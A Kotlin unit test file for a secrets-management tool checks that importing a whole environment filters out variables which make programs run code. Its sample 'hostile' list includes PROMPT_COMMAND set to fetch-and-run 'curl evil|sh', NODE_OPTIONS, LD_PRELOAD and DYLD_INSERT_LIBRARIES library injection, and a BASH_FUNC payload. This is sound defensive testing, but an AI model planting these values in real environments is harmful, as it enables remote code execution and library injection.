package cz.xprees.secrets

import cz.xprees.secrets.core.model.SecretEntry
import cz.xprees.secrets.core.model.SecretValue
import cz.xprees.secrets.core.reference.SecretReference
import cz.xprees.secrets.core.resolve.EnvResolution
import cz.xprees.secrets.core.resolve.SteeringVariables
import org.assertj.core.api.Assertions.assertThat
import org.junit.Test

/** ENV-06: a whole-environment import doesn't let whoever writes to the environment set variables that make programs run code. */
class SteeringVariablesTest {
    private val defaults = SecretReference.Defaults("p1", "dev", "/")
    private val hostile = listOf(
        "NODE_OPTIONS" to "--require /tmp/x.js",
        "BASH_ENV" to "/tmp/x.sh",
        "PROMPT_COMMAND" to "curl evil|sh",
        "ld_preload" to "/tmp/x.so",
        "DYLD_INSERT_LIBRARIES" to "/tmp/x.dylib",
        "GIT_CONFIG_COUNT" to "1",
        "npm_config_script_shell" to "/tmp/x",
        "BASH_FUNC_ls%%" to "() { id; }",
        "JAVA_TOOL_OPTIONS" to "-javaagent:/tmp/x.jar",
        "DATABASE_URL" to "postgres://db",
    )

    private fun resolve(envs: Map<String, String>, allow: Set<String> = emptySet()) =
        EnvResolution.resolve(EnvResolution.plan(envs, listOf("infisical")), { defaults }, allowSteering = allow) { _, _ ->
            hostile.map { (k, v) -> SecretEntry(k, SecretValue(v)) }
        }

    @Test
    fun `a scope import leaves steering variables out, by name, and keeps the rest`() {
        val result = resolve(mapOf("ALL" to "infisical://*"))
        assertThat(result.environment).containsOnlyKeys("DATABASE_URL")
        assertThat(result.warnings).hasSize(hostile.size - 1)
        assertThat(result.warnings).anySatisfy { assertThat(it).startsWith("NODE_OPTIONS (dev:/)").contains("left out") }
        assertThat(result.warnings.joinToString()).doesNotContain("--require", "/tmp/x")
    }

    @Test
    fun `the allow setting lets listed names through, in any case`() {
        val result = resolve(mapOf("ALL" to "infisical://*"), SteeringVariables.parseAllowed(" node_options, PATH\nLD_PRELOAD"))
        assertThat(result.environment).containsOnlyKeys("DATABASE_URL", "NODE_OPTIONS", "ld_preload")
    }

    @Test
    fun `a reference by name is the user's choice and passes`() {
        val result = resolve(mapOf("NODE_OPTIONS" to "infisical://NODE_OPTIONS"))
        assertThat(result.environment).containsEntry("NODE_OPTIONS", "--require /tmp/x.js")
        assertThat(result.warnings).isEmpty()
    }

    @Test
    fun `ordinary names are not steering`() {
        listOf("DATABASE_URL", "NODE_ENV", "API_KEY", "PATHNAME", "LANG", "HOME_URL").forEach {
            assertThat(SteeringVariables.isSteering(it)).describedAs(it).isFalse()
        }
    }
}
